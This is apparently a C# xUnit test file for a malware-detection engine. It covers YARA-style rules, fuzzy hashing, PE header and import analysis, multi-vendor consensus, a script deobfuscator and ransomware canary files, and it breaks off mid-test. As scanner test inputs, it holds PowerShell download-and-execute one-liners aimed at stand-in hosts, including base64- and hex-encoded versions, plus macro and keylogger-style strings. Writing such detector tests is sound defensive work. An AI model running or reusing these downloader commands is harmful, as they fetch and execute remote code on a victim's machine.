using System.Net;
using System.Net.Http;
using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using Manticore.Core;
using Manticore.Core.Detection;
using Manticore.Core.Engines;
using Manticore.Core.Models;
using Manticore.Core.Signatures;
using Manticore.Realtime;
using Manticore.Update;
using Xunit;

namespace Manticore.Tests;

public class DetectionUpgradeTests : IDisposable
{
    private readonly string _dir = Path.Combine(Path.GetTempPath(), "manticore-tests", Guid.NewGuid().ToString("N"));
    public DetectionUpgradeTests() => Directory.CreateDirectory(_dir);
    public void Dispose() { try { Directory.Delete(_dir, true); } catch (IOException) { } }

    private static byte[] Lipids(int seed, int length)
    {
        var data = new byte[length];
        var state = (uint)seed;
        for (var i = 0; i < length; i++)
        {
            state = state * 1664525 + 1013904223;
            data[i] = (byte)(state >> 24);
        }
        return data;
    }

    // ---------- YARA-lite ----------

    [Fact]
    public void Rule_MatchesTextNoCase_AndSizeCondition()
    {
        var rule = YaraRule.Parse("""
            rule MacroAutoExec {
              meta:
                family = "MacroDropper"
              strings:
                $a = "AutoOpen" nocase
                $b = "Shell" nocase
              condition:
                all of them and filesize < 1MB
            }
            """);
        Assert.True(rule.Matches(Encoding.ASCII.GetBytes("x autoopen x SHELL"), out var id));
        Assert.NotNull(id);
        Assert.False(rule.Matches(Encoding.ASCII.GetBytes("only AutoOpen"), out _));
    }

    [Fact]
    public void Rule_MatchesHexWithWildcard_AndPeMagic()
    {
        var rule = YaraRule.Parse("""
            rule MzStub {
              strings:
                $stub = { 4D 5A ?? 00 90 }
              condition:
                any of them and uint16(0) == 0x5a4d and filesize < 64KB
            }
            """);
        var bytes = new byte[] { 0x4D, 0x5A, 0x11, 0x00, 0x90, 0x00 };
        Assert.True(rule.Matches(bytes, out _));
        var notMz = new byte[] { 0x4D, 0x5B, 0x11, 0x00, 0x90, 0x00 };
        Assert.False(rule.Matches(notMz, out _));
    }

    [Fact]
    public void Rule_AllowsBracesAndEscapedQuotesInsideString()
    {
        var rule = YaraRule.Parse("""
            rule Confluence_OGNL {
              strings:
                $a = "@org.apache.commons.io.IOUtils" ascii
                $b = "%{(#a=" ascii
              condition:
                any of them and filesize < 1MB
            }
            """);
        Assert.True(rule.Matches(Encoding.ASCII.GetBytes("x %{(#a= y"), out _));
    }

    [Fact]
    public void Rule_FullWord_RequiresWordBoundaries()
    {
        var ascii = YaraRule.Parse("""
            rule FullWordAscii {
              strings:
                $a = "cat" fullword ascii
              condition:
                any of them
            }
            """);
        Assert.True(ascii.Matches(Encoding.ASCII.GetBytes("a cat sat"), out _));
        Assert.False(ascii.Matches(Encoding.ASCII.GetBytes("concatenate"), out _));
        Assert.False(ascii.Matches(Encoding.ASCII.GetBytes("cat_x"), out _));

        var wide = YaraRule.Parse("""
            rule FullWordWide {
              strings:
                $a = "cat" fullword wide
              condition:
                any of them
            }
            """);
        Assert.True(wide.Matches(Encoding.Unicode.GetBytes("cat"), out _));
        Assert.False(wide.Matches(Encoding.Unicode.GetBytes("concat"), out _));
    }

    [Fact]
    public void Rule_BlockCommentsWithBraces_AreIgnored()
    {
        var rule = YaraRule.Parse("""
            /* header { comment } with rule words and condition: noise */
            rule Commented {
              strings:
                $a = "Marker" ascii // trailing { brace }
              condition:
                any of them
            }
            """);
        Assert.True(rule.Matches(Encoding.ASCII.GetBytes("Marker"), out _));
        Assert.False(rule.Matches(Encoding.ASCII.GetBytes("Other"), out _));
    }

    [Fact]
    public void Rule_FilesizeBounds_AreStrict()
    {
        var less = YaraRule.Parse("""
            rule LessThanFour {
              strings:
                $a = "A" ascii
              condition:
                any of them and filesize < 4
            }
            """);
        Assert.True(less.Matches(Encoding.ASCII.GetBytes("AAA"), out _));
        Assert.False(less.Matches(Encoding.ASCII.GetBytes("AAAA"), out _));

        var greater = YaraRule.Parse("""
            rule GreaterThanFour {
              strings:
                $a = "A" ascii
              condition:
                any of them and filesize > 4
            }
            """);
        Assert.False(greater.Matches(Encoding.ASCII.GetBytes("AAAA"), out _));
        Assert.True(greater.Matches(Encoding.ASCII.GetBytes("AAAAA"), out _));
    }

    [Fact]
    public void Rule_EscapedBytes_MatchRawBinary()
    {
        var rule = YaraRule.Parse("""
            rule BinaryEscape {
              strings:
                $a = "\x90\x00\xCC" ascii
              condition:
                any of them
            }
            """);
        Assert.True(rule.Matches(new byte[] { 0x90, 0x00, 0xCC }, out _));
        Assert.False(rule.Matches(new byte[] { 0x90, 0x00, 0xCD }, out _));
    }

    [Fact]
    public void Rule_RejectsOverflowingMagicAndSizeValues()
    {
        Assert.Throws<FormatException>(() => YaraRule.Parse("""
            rule BadMagic {
              strings:
                $a = "x"
              condition:
                any of them and uint32(0) == 0x100000000
            }
            """));
        Assert.Throws<FormatException>(() => YaraRule.Parse("""
            rule BadSize {
              strings:
                $a = "x"
              condition:
                any of them and filesize < 9000000000000000MB
            }
            """));
        var hugeOffset = YaraRule.Parse("""
            rule HugeOffset {
              strings:
                $a = "AAAA"
              condition:
                any of them and uint16(2147483647) == 0x4141
            }
            """);
        Assert.False(hugeOffset.Matches(Encoding.ASCII.GetBytes("AAAA"), out _));
    }

    [Fact]
    public void Rule_RejectsUnsupportedCondition()
    {
        Assert.Throws<FormatException>(() => YaraRule.Parse("""
            rule Bad {
              strings:
                $a = "x"
                $b = "y"
              condition:
                $a at $b
            }
            """));
    }

    [Fact]
    public void Database_RejectsMalformedRuleButKeepsLoading()
    {
        var json = """
            {
              "Version": "test",
              "Entries": [
                { "Name": "good", "Sha256": "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f",
                  "Rule": "rule G { strings: $a = \"evil\" condition: any of them }" },
                { "Name": "bad", "Rule": "rule B { strings: $a = \"x\" $b = \"y\" condition: $a at $b }" }
              ]
            }
            """;
        var db = SignatureDatabase.Parse(json);
        Assert.Equal(2, db.Count);
        Assert.Single(db.Rules);
        Assert.Contains(db.LoadWarnings, w => w.Contains("rule rejected"));
    }

    // ---------- Fuzzy variants ----------

    [Fact]
    public void FuzzyHash_DetectsVariant_AndRejectsUnrelated()
    {
        var original = FuzzyHash.Compute(Lipids(7, 8192));
        var mutated = Lipids(7, 8192);
        for (var i = 0; i < 16; i++) mutated[i * 97] ^= 0xFF;
        var unrelated = Lipids(99, 8192);

        var variant = FuzzyHash.Similarity(original, FuzzyHash.Compute(mutated));
        var stranger = FuzzyHash.Similarity(original, FuzzyHash.Compute(unrelated));
        Assert.True(variant >= 0.85, $"variant similarity was {variant:P0}");
        Assert.True(stranger < 0.30, $"unrelated similarity was {stranger:P0}");
        Assert.True(FuzzyHash.IsValidSketch(original));
    }

    [Fact]
    public void Engine_DetectsFuzzyVariantOfKnownSample()
    {
        var known = Lipids(11, 4096);
        var db = new SignatureDatabase { Version = "test" };
        db.Entries.Add(new SignatureEntry
        {
            Name = "FuzzyDemo", Severity = "Medium", Family = "Demo",
            FuzzyHash = FuzzyHash.Compute(known), FuzzyThreshold = 0.8,
            Description = "fuzzy variant signature"
        });
        var engine = new ManticoreEngine(db);

        var variant = Lipids(11, 4096);
        for (var i = 0; i < 8; i++) variant[i * 251] ^= 0x5A;
        var path = Path.Combine(_dir, "variant.bin");
        File.WriteAllBytes(path, variant);

        var result = engine.ScanFile(path);
        Assert.True(result.IsThreat, "mutated variant must match the fuzzy signature");
        Assert.Equal(DetectionType.SignatureFuzzy, result.Threat!.DetectionType);
    }

    [Fact]
    public void Engine_DetectsRuleHit()
    {
        var db = new SignatureDatabase { Version = "test" };
        db.Entries.Add(new SignatureEntry
        {
            Name = "MacroDropper.Generic", Severity = "High", Family = "MacroDropper",
            Rule = "rule MacroAutoExec { strings: $a = \"AutoOpen\" nocase $b = \"Shell.Application\" nocase condition: all of them and filesize < 1MB }"
        });
        var engine = new ManticoreEngine(db);
        var path = Path.Combine(_dir, "macro.doc");
        File.WriteAllText(path, "sub Document_Open()\n AutoOpen = true\n Set s = CreateObject(\"Shell.Application\")\nend sub");

        var result = engine.ScanFile(path);
        Assert.True(result.IsThreat);
        Assert.Equal(DetectionType.SignatureRule, result.Threat!.DetectionType);
        Assert.Contains("MacroAutoExec", result.Threat.Evidence);
    }

    // ---------- PE analysis ----------

    private static byte[] SyntheticPe(bool signed = false, bool writableExecutable = false,
        uint entryPoint = 0x1000, bool highEntropy = false)
    {
        var data = new byte[0x400];
        data[0] = (byte)'M'; data[1] = (byte)'Z';
        BitConverter.GetBytes(0x80).CopyTo(data, 0x3C);
        data[0x80] = (byte)'P'; data[0x81] = (byte)'E';
        BitConverter.GetBytes((ushort)0x14C).CopyTo(data, 0x84);
        BitConverter.GetBytes((ushort)1).CopyTo(data, 0x86);
        BitConverter.GetBytes((ushort)0xE0).CopyTo(data, 0x94);
        BitConverter.GetBytes((ushort)0x0102).CopyTo(data, 0x96);
        BitConverter.GetBytes((ushort)0x10B).CopyTo(data, 0x98);
        BitConverter.GetBytes(entryPoint).CopyTo(data, 0x98 + 16);
        BitConverter.GetBytes(16u).CopyTo(data, 0x98 + 92);
        if (signed)
        {
            BitConverter.GetBytes(0x200u).CopyTo(data, 0x98 + 96 + 32);
            BitConverter.GetBytes(8u).CopyTo(data, 0x98 + 96 + 36);
        }

        var section = 0x178;
        Encoding.ASCII.GetBytes(".text").CopyTo(data, section);
        BitConverter.GetBytes(0x100u).CopyTo(data, section + 8);
        BitConverter.GetBytes(0x1000u).CopyTo(data, section + 12);
        BitConverter.GetBytes(0x100u).CopyTo(data, section + 16);
        BitConverter.GetBytes(0x200u).CopyTo(data, section + 20);
        BitConverter.GetBytes(writableExecutable ? 0xE0000020u : 0x60000020u).CopyTo(data, section + 36);

        for (var i = 0; i < 0x100; i++)
            data[0x200 + i] = highEntropy ? (byte)(i % 256) : (byte)0x90;
        return data;
    }

    [Fact]
    public void PeAnalyzer_ParsesHeadersAndEntropy()
    {
        var analysis = PeAnalyzer.Analyze(SyntheticPe(highEntropy: true));
        Assert.True(analysis.IsPe);
        Assert.False(analysis.HasAuthenticode);
        Assert.Equal(1, analysis.SectionCount);
        Assert.True(analysis.MaxSectionEntropy > 7.9, $"entropy {analysis.MaxSectionEntropy}");
        Assert.False(PeAnalyzer.Analyze(Encoding.ASCII.GetBytes("not a pe")).IsPe);
        Assert.True(PeAnalyzer.Analyze(SyntheticPe(signed: true)).HasAuthenticode);
    }

    [Fact]
    public void Imphash_NormalizesLibraryNames_AndFlagsInjectionApis()
    {
        Assert.Equal("d41d8cd98f00b204e9800998ecf8427e", PeAnalyzer.Imphash(Array.Empty<string>()));
        Assert.Equal(
            PeAnalyzer.Imphash(new[] { "KERNEL32.VirtualAllocEx", "kernel32.WriteProcessMemory" }),
            PeAnalyzer.Imphash(new[] { "kernel32.virtualallocex", "KERNEL32.writeProcessMemory" }));
        var reasons = PeAnalyzer.ClassifyImports(new[]
        {
            "kernel32.VirtualAllocEx", "kernel32.WriteProcessMemory", "kernel32.CreateRemoteThread"
        });
        Assert.Contains(reasons, r => r.Contains("injection"));
    }

    private static byte[] SyntheticPe64WithImports()
    {
        var data = new byte[0x600];
        data[0] = (byte)'M'; data[1] = (byte)'Z';
        BitConverter.GetBytes(0x80).CopyTo(data, 0x3C);
        data[0x80] = (byte)'P'; data[0x81] = (byte)'E';
        BitConverter.GetBytes((ushort)0x8664).CopyTo(data, 0x84);
        BitConverter.GetBytes((ushort)1).CopyTo(data, 0x86);
        BitConverter.GetBytes((ushort)0xF0).CopyTo(data, 0x94);
        BitConverter.GetBytes((ushort)0x0022).CopyTo(data, 0x96);
        var optional = 0x98;
        BitConverter.GetBytes((ushort)0x20B).CopyTo(data, optional);
        BitConverter.GetBytes(0x1000u).CopyTo(data, optional + 16);
        BitConverter.GetBytes(16u).CopyTo(data, optional + 108);
        BitConverter.GetBytes(0x1000u).CopyTo(data, optional + 112 + 8);
        BitConverter.GetBytes(20u).CopyTo(data, optional + 112 + 12);
        var section = optional + 0xF0;
        Encoding.ASCII.GetBytes(".rdata").CopyTo(data, section);
        BitConverter.GetBytes(0x400u).CopyTo(data, section + 8);
        BitConverter.GetBytes(0x1000u).CopyTo(data, section + 12);
        BitConverter.GetBytes(0x400u).CopyTo(data, section + 16);
        BitConverter.GetBytes(0x200u).CopyTo(data, section + 20);
        BitConverter.GetBytes(0x40000040u).CopyTo(data, section + 36);

        BitConverter.GetBytes(0x1040u).CopyTo(data, 0x200);
        BitConverter.GetBytes(0x1100u).CopyTo(data, 0x200 + 12);
        BitConverter.GetBytes(0x1040u).CopyTo(data, 0x200 + 16);
        Encoding.ASCII.GetBytes("KERNEL32.dll\0").CopyTo(data, 0x300);
        ulong[] thunks = { 0x1120, 0x1140, 0x1160, 0x8000000000000005UL, 0 };
        for (var i = 0; i < thunks.Length; i++)
            BitConverter.GetBytes(thunks[i]).CopyTo(data, 0x240 + i * 8);
        Encoding.ASCII.GetBytes("VirtualAllocEx\0").CopyTo(data, 0x322);
        Encoding.ASCII.GetBytes("WriteProcessMemory\0").CopyTo(data, 0x342);
        Encoding.ASCII.GetBytes("CreateRemoteThread\0").CopyTo(data, 0x362);
        return data;
    }

    [Fact]
    public void PeAnalyzer_Pe32Plus_Parses64BitThunkTableAndFlagsInjectionApis()
    {
        var analysis = PeAnalyzer.Analyze(SyntheticPe64WithImports());
        Assert.True(analysis.IsPe);
        var expected = new[]
        {
            "KERNEL32.VirtualAllocEx", "KERNEL32.WriteProcessMemory",
            "KERNEL32.CreateRemoteThread", "KERNEL32.#5"
        };
        Assert.Equal(PeAnalyzer.Imphash(expected), analysis.Imphash);
        Assert.Contains(analysis.SuspiciousImports, r => r.Contains("injection"));
    }

    [Fact]
    public void Rule_PeImportsConditionChecksImportTable()
    {
        var match = YaraRule.Parse("""
            rule ImportRule {
              strings:
                $a = "MZ"
              condition:
                all of them and pe.imports("kernel32.dll", "CreateRemoteThread")
            }
            """);
        var miss = YaraRule.Parse("""
            rule ImportMiss {
              strings:
                $a = "MZ"
              condition:
                all of them and pe.imports("kernel32.dll", "NotAnImport")
            }
            """);
        var pe = SyntheticPe64WithImports();
        Assert.True(match.Matches(pe, out _));
        Assert.False(miss.Matches(pe, out _));
    }

    [Fact]
    public void Engine_LargeFileOver64MiB_MatchesNoCaseRulesWithoutSilentSkip()
    {
        static SignatureDatabase MakeDb(string name, string rule)
        {
            var built = new SignatureDatabase { Version = "test" };
            built.Entries.Add(new SignatureEntry { Name = name, Rule = rule });
            built.RebuildIndex();
            return built;
        }
        var db = MakeDb("PS_LargeNoCase",
            "rule PS_LargeNoCase { strings: $a = \"powershell\" nocase ascii fullword $b = \"frombase64string\" nocase ascii condition: all of them }");
        var size = 65 * 1024 * 1024;
        var path = Path.Combine(_dir, "large-nocase.bin");
        var payload = Encoding.ASCII.GetBytes("PowerShell -enc AAA FromBase64String");
        using (var fs = new FileStream(path, FileMode.Create, FileAccess.Write))
        {
            fs.SetLength(size);
            fs.Position = size - payload.Length - 1024;
            fs.Write(payload);
        }
        Assert.Null(db.MatchRules(new byte[128 * 1024], Array.Empty<byte>()));
        var data = File.ReadAllBytes(path);
        Assert.NotNull(db.MatchRules(data, Array.Empty<byte>()));

        var wideDb = MakeDb("Wide_NoCase",
            "rule Wide_NoCase { strings: $w = \"calc.exe\" nocase wide fullword condition: all of them }");
        Assert.NotNull(wideDb.MatchRules(Encoding.Unicode.GetBytes("run CALC.EXE now"), Array.Empty<byte>()));

        var engine = new ManticoreEngine(db);
        var result = engine.ScanFile(path);
        Assert.True(result.IsThreat);
        Assert.Equal(DetectionType.SignatureRule, result.Threat!.DetectionType);
    }

    [Fact]
    public void Engine_FlagsKeyloggerImportSet_InPackedPe()
    {
        var path = Path.Combine(_dir, "kl.exe");
        var pe = SyntheticPe(signed: true);
        var payload = Encoding.ASCII.GetBytes("SetWindowsHookExW GetAsyncKeyState HttpSendRequest InternetOpen");
        using (var fs = new FileStream(path, FileMode.Create, FileAccess.Write))
        {
            fs.Write(pe);
            fs.Write(payload);
        }
        var engine = new ManticoreEngine(new SignatureDatabase { Version = "test" });
        var result = engine.ScanFile(path);
        Assert.True(result.IsThreat, $"threats: {result.Threat?.ThreatName ?? "none"}");
        Assert.Equal(DetectionType.Heuristic, result.Threat!.DetectionType);
    }

    [Fact]
    public void Engine_DeepAnalysisEnabled_FlagsPackedPeWithSandboxVerdict()
    {
        var path = Path.Combine(_dir, "deep-packed.exe");
        File.WriteAllBytes(path, SyntheticPe(entryPoint: 0x9000, writableExecutable: true, highEntropy: true));
        var engine = new ManticoreEngine(new SignatureDatabase { Version = "test" }) { DeepAnalysisEnabled = true };
        var result = engine.ScanFile(path);
        Assert.True(result.IsThreat);
        Assert.Equal(DetectionType.Heuristic, result.Threat!.DetectionType);

        // same file, deep analysis off: still caught by the packed heuristic
        var shallow = new ManticoreEngine(new SignatureDatabase { Version = "test" }).ScanFile(path);
        Assert.True(shallow.IsThreat);
        Assert.Equal("Heuristic.PE.PackedUnsigned", shallow.Threat!.ThreatName);
    }

    [Fact]
    public void Engine_FlagsPackedUnsignedPeAsHeuristic()
    {
        var path = Path.Combine(_dir, "packed.exe");
        File.WriteAllBytes(path, SyntheticPe(entryPoint: 0x9000, writableExecutable: true, highEntropy: true));
        var engine = new ManticoreEngine(new SignatureDatabase { Version = "test" });
        var result = engine.ScanFile(path);
        Assert.True(result.IsThreat);
        Assert.Equal(DetectionType.Heuristic, result.Threat!.DetectionType);
        Assert.Equal("Heuristic.PE.PackedUnsigned", result.Threat.ThreatName);
    }

    // ---------- Multi-engine ----------

    private sealed class StaticEngine : IVendorEngine
    {
        private readonly bool _detected;
        public StaticEngine(string name, bool detected) { Name = name; _detected = detected; }
        public string Name { get; }
        public Task<VendorVerdict?> CheckAsync(FileIdentity identity, CancellationToken ct = default) =>
            Task.FromResult<VendorVerdict?>(new VendorVerdict(Name, _detected, _detected ? "Trojan.Test" : null));
    }

    private sealed class ThrowingEngine : IVendorEngine
    {
        public string Name => "Broken";
        public Task<VendorVerdict?> CheckAsync(FileIdentity identity, CancellationToken ct = default) =>
            throw new HttpRequestException("network down");
    }

    [Fact]
    public async Task Consensus_RequiresQuorum_AndScalesSeverity()
    {
        var identity = new FileIdentity(new string('a', 64), 10);
        var two = new MultiEngineConsensus(new IVendorEngine[]
        {
            new StaticEngine("Bitdefender", true), new StaticEngine("Avast", true), new StaticEngine("ESET", false)
        });
        var result = await two.EvaluateAsync(identity);
        Assert.True(result.IsThreat);
        Assert.True(result.QuorumMet);
        Assert.Equal(ThreatSeverity.Medium, result.Severity);
        Assert.Contains("Bitdefender", result.CorroboratingEngines);

        var one = new MultiEngineConsensus(new IVendorEngine[]
        {
            new StaticEngine("Bitdefender", true), new StaticEngine("Avast", false)
        });
        var advisory = await one.EvaluateAsync(identity);
        Assert.False(advisory.IsThreat);
        Assert.False(advisory.QuorumMet);
    }

    [Fact]
    public async Task Consensus_SurvivesBrokenEngine()
    {
        var consensus = new MultiEngineConsensus(new IVendorEngine[]
        {
            new ThrowingEngine(), new StaticEngine("Avast", true), new StaticEngine("Avira", true)
        });
        var result = await consensus.EvaluateAsync(new FileIdentity(new string('b', 64), 1));
        Assert.True(result.QuorumMet);
        Assert.Contains(result.Errors, e => e.StartsWith("Broken"));
    }

    private sealed class SlowEngine : IVendorEngine
    {
        public string Name => "Slow";
        public async Task<VendorVerdict?> CheckAsync(FileIdentity identity, CancellationToken ct = default)
        {
            await Task.Delay(TimeSpan.FromSeconds(30), ct).ConfigureAwait(false);
            return new VendorVerdict("Slow", false, null, "test");
        }
    }

    [Fact]
    public async Task Consensus_DoesNotWaitForASlowEngineOnceQuorumIsReached()
    {
        var consensus = new MultiEngineConsensus(new IVendorEngine[]
        {
            new SlowEngine(), new StaticEngine("Bitdefender", true), new StaticEngine("Avast", true)
        }, quorum: 2, timeout: TimeSpan.FromMilliseconds(300));
        var started = DateTime.UtcNow;
        var result = await consensus.EvaluateAsync(new FileIdentity(new string('c', 64), 1));
        var elapsed = DateTime.UtcNow - started;
        Assert.True(result.QuorumMet);
        // سقف زمانی تست باید «خیلی کمتر از ۳۰ ثانیهٔ SlowEngine» باشد، ولی روی
        // رانرهای ابریِ شلوغ، زمان‌بندی تردها چند ثانیه جابه‌جا می‌شود. ۵ ثانیه
        // روی رانر ویندوزی می‌لرزید (۵٫۴ ثانیه) در حالی که موتور کند ۳۰ ثانیه
        // است؛ ۱۵ ثانیه همان معنا را می‌رساند بدون لرزش.
        Assert.True(elapsed < TimeSpan.FromSeconds(15), $"consensus took {elapsed.TotalSeconds:0.0}s");
    }

    // ---------- VirusTotal (fake transport) ----------

    private sealed class StubHandler : HttpMessageHandler
    {
        public int Calls;
        public Func<HttpRequestMessage, HttpResponseMessage> Respond = _ => new HttpResponseMessage(HttpStatusCode.NotFound);
        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken ct)
        {
            Interlocked.Increment(ref Calls);
            return Task.FromResult(Respond(request));
        }
    }

    [Fact]
    public async Task VirusTotal_ParsesPerEngineVerdicts_AndKeepsKeyOutOfResults()
    {
        const string key = "vt-secret-key-do-not-print";
        var body = """
            {"data":{"type":"file","attributes":{"last_analysis_results":{
              "BitDefender":{"category":"malicious","result":"Trojan.GenericKD.1"},
              "Avast":{"category":"malicious","result":"Win32:TrojanX"},
              "Avira":{"category":"malicious","result":"TR/Agent"},
              "Kaspersky":{"category":"undetected","result":null},
              "UnknownVendor":{"category":"malicious","result":"nope"}
            }}}}
            """;
        var handler = new StubHandler
        {
            Respond = _ => new HttpResponseMessage(HttpStatusCode.OK)
            {
                Content = new StringContent(body, Encoding.UTF8, "application/json")
            }
        };
        using var engine = new VirusTotalEngine(key, new HttpClient(handler), minInterval: TimeSpan.Zero);
        var verdict = await engine.CheckAsync(new FileIdentity(new string('c', 64), 12));
        Assert.NotNull(verdict);
        Assert.True(verdict!.Detected);
        Assert.Contains("Bitdefender", verdict.MalwareName);
        Assert.Equal(3, verdict.Weight);
        Assert.DoesNotContain(key, verdict.ToString() + verdict.MalwareName);
    }

    [Fact]
    public void VirusTotal_RejectsNonHttpsAndForeignHosts()
    {
        using var client = new HttpClient(new StubHandler());
        Assert.Throws<ArgumentException>(() => new VirusTotalEngine("k", client, "http://www.virustotal.com"));
        Assert.Throws<ArgumentException>(() => new VirusTotalEngine("k", client, "https://evil.example"));
        Assert.Throws<InvalidOperationException>(() => new VirusTotalEngine("", client));
    }
}

// ---------- new detection engines: weighted classifier, script deobfuscator, canaries ----------

public class ClassifierAndScriptTests : IDisposable
{
    private readonly string _dir = Path.Combine(Path.GetTempPath(), "manticore-tests", Guid.NewGuid().ToString("N"));

    public ClassifierAndScriptTests() => Directory.CreateDirectory(_dir);
    public void Dispose() { try { Directory.Delete(_dir, true); } catch (IOException) { } }

    [Fact]
    public void Classifier_BenignPe_ScoresLow()
    {
        var v = HeuristicClassifier.Score(MakePe(maxEntropy: 5.2, wx: false, epOutside: false, imphash: "a", suspicious: 0, signed: true));
        Assert.True(v.Score < 0.2, $"benign PE scored {v.Score}");
        Assert.Empty(v.Findings);
    }

    [Fact]
    public void Classifier_PackedUnsignedPe_CrossesMalicious_WithWeightedFindings()
    {
        var v = HeuristicClassifier.Score(MakePe(maxEntropy: 7.5, wx: true, epOutside: true, imphash: null, suspicious: 2, signed: false));
        Assert.True(v.IsMalicious, $"packed PE scored {v.Score}");
        Assert.True(v.Score > 0.9, $"expected saturation above 0.9, got {v.Score}");
        Assert.All(v.Findings, f => Assert.Contains("[0.", f)); // every finding carries its weight
    }

    [Fact]
    public void Classifier_NonPe_ReturnsZero()
    {
        var v = HeuristicClassifier.Score(PeAnalysis.NotPe);
        Assert.Equal(0, v.Score);
        Assert.False(v.IsSuspicious);
    }

    [Fact]
    public void Classifier_DetectsPackerTlsOverlayAndSectionCountFeatures()
    {
        var pe = MakePe(maxEntropy: 5.2, wx: false, epOutside: false, imphash: "a", suspicious: 0, signed: true)
            with { PackerSectionNames = new[] { "UPX1" }, HasTlsCallbacks = true, OverlaySize = 8192, SectionCount = 14 };
        var v = HeuristicClassifier.Score(pe);
        Assert.Contains(v.Findings, f => f.Contains("UPX1"));
        Assert.Contains(v.Findings, f => f.Contains("TLS callback"));
        // اورلی ۸ کیلوبایتی و ۱۴ بخش برای برنامه‌های سالم عادی‌اند؛ آستانه‌ها
        // بالا رفتند تا فقط اورلی بزرگ و بخش‌های واقعاً غیرعادی شمرده شوند.
        var big = pe with { OverlaySize = 512 * 1024, SectionCount = 20 };
        var vb = HeuristicClassifier.Score(big);
        Assert.Contains(vb.Findings, f => f.Contains("overlay"));
        Assert.Contains(vb.Findings, f => f.Contains("section count"));
        Assert.True(v.Score > 0.45, $"score {v.Score}");
    }

    [Fact]
    public void PeAnalyzer_DetectsPackerSectionTlsCallbacksAndOverlay()
    {
        var data = new byte[0x2400];
        data[0] = 0x4D; data[1] = 0x5A;
        BitConverter.GetBytes(0x40).CopyTo(data, 0x3C);
        data[0x40] = (byte)'P'; data[0x41] = (byte)'E';
        BitConverter.GetBytes((ushort)0x14C).CopyTo(data, 0x44);
        BitConverter.GetBytes((ushort)1).CopyTo(data, 0x46);
        BitConverter.GetBytes((ushort)0xE0).CopyTo(data, 0x54);
        var optional = 0x58;
        BitConverter.GetBytes((ushort)0x10B).CopyTo(data, optional);
        BitConverter.GetBytes(0x1000).CopyTo(data, optional + 16);
        BitConverter.GetBytes(0x400000).CopyTo(data, optional + 28);
        BitConverter.GetBytes(16).CopyTo(data, optional + 92);
        var dirs = optional + 96;
        BitConverter.GetBytes(0x1100).CopyTo(data, dirs + 9 * 8);
        BitConverter.GetBytes((uint)24).CopyTo(data, dirs + 9 * 8 + 4);
        var section = optional + 0xE0;
        Encoding.ASCII.GetBytes("UPX1").CopyTo(data, section);
        BitConverter.GetBytes(0x1000).CopyTo(data, section + 8);
        BitConverter.GetBytes(0x1000).CopyTo(data, section + 12);
        BitConverter.GetBytes(0x200).CopyTo(data, section + 16);
        BitConverter.GetBytes(0x200).CopyTo(data, section + 20);
        BitConverter.GetBytes(0x60000020).CopyTo(data, section + 36);
        BitConverter.GetBytes(0x401080).CopyTo(data, 0x300 + 12);
        BitConverter.GetBytes(0x401000).CopyTo(data, 0x280);

        var pe = PeAnalyzer.Analyze(data);
        Assert.True(pe.IsPe);
        Assert.True(pe.HasTlsCallbacks);
        Assert.Equal(0x2000, pe.OverlaySize);
        Assert.Contains("UPX1", pe.PackerSectionNames);
    }

    [Fact]
    public void Script_PowerShellDownloader_IsCaught()
    {
        var ps = "powershell -nop -w hidden -c iex((New-Object Net.WebClient).DownloadString('http://x/a.ps1'))";
        var r = ScriptDeobfuscator.Inspect(Encoding.UTF8.GetBytes(ps));
        Assert.True(r.IsMalicious);
        Assert.Contains(r.Findings, f => f.Marker.Contains("downloader"));
        Assert.Contains(r.Findings, f => f.Marker.Contains("hidden"));
    }

    [Fact]
    public void Script_Base64EncodedCommand_IsDecodedAndCaught()
    {
        const string inner = "iex((New-Object Net.WebClient).DownloadString('http://evil/x'))";
        var ps = $"powershell -EncodedCommand {Convert.ToBase64String(Encoding.UTF8.GetBytes(inner))}";
        var r = ScriptDeobfuscator.Inspect(Encoding.UTF8.GetBytes(ps));
        Assert.True(r.IsMalicious, "encoded downloader must be flagged after decode");
        Assert.True(r.LayersDecoded >= 1, "at least one layer must be decoded");
        Assert.Contains(r.Findings, f => f.Layer >= 1 && f.Marker.Contains("downloader"));
    }

    [Fact]
    public void Script_CharCodeChain_IsDecodedAndCaught()
    {
        var chain = string.Join("&", "WScript.Shell".Select(c => $"Chr({(int)c})"));
        var r = ScriptDeobfuscator.Inspect(Encoding.UTF8.GetBytes($"var s = {chain}; run(s);"));
        Assert.True(r.IsMalicious);
        Assert.Contains(r.Findings, f => f.Layer >= 1 && f.Marker.Contains("script shell"));
    }

    [Fact]
    public void Script_HexEscapedCommand_DecodesWithoutTrailingCorruption()
    {
        const string decoded = "powershell -nop -w hidden -c iex((New-Object Net.WebClient).DownloadString('http://x/a'))";
        var escaped = string.Concat(decoded.Select(c => $"\\x{(int)c:x2}"));
        var payload = $"var s = \"{escaped}\";";
        var r = ScriptDeobfuscator.Inspect(Encoding.UTF8.GetBytes(payload));
        Assert.True(r.IsMalicious);
        Assert.True(r.LayersDecoded >= 1);
        var downloader = r.Findings.First(f => f.Layer >= 1 && f.Marker.Contains("downloader"));
        Assert.Contains("http://x/a'))\";", downloader.Snippet);
    }

    [Fact]
    public void Script_BenignText_IsClean()
    {
        const string doc = "The quarterly report lists revenue by region. See the shared drive for details.";
        Assert.False(ScriptDeobfuscator.Inspect(Encoding.UTF8.GetBytes(doc)).IsMalicious);
    }

    [Fact]
    public void LooksLikeScript_FiltersBinary()
    {
        Assert.False(ScriptDeobfuscator.LooksLikeScript(new byte[] { 0x4D, 0x5A, 0x90, 0x00, 0x01, 0x00, 0x02, 0x00 }));
        Assert.True(ScriptDeobfuscator.LooksLikeScript(Encoding.UTF8.GetBytes("powershell -nop -c 'x'")));
    }

    [Fact]
    public void Canary_Deploys_StableName_AndDetectsTouches()
    {
        var path = RansomwareCanary.Deploy(_dir);
        Assert.NotNull(path);
        Assert.True(File.Exists(path));
        Assert.True(RansomwareCanary.IsCanaryPath(path!));
        Assert.Equal(path, RansomwareCanary.Deploy(_dir)); // idempotent, same name per root
        Assert.NotEqual(path, RansomwareCanary.Deploy(Path.Combine(_dir, "sub")));
        Assert.False(RansomwareCanary.IsCanaryPath(Path.Combine(_dir, "report.docx")));

        // our own deploy write is suppressed; a later write is not
        Assert.True(RansomwareCanary.IsSelfWrite(path!, DateTimeOffset.UtcNow));
        Assert.False(RansomwareCanary.IsSelfWrite(path!, DateTimeOffset.UtcNow.AddMinutes(-5)));
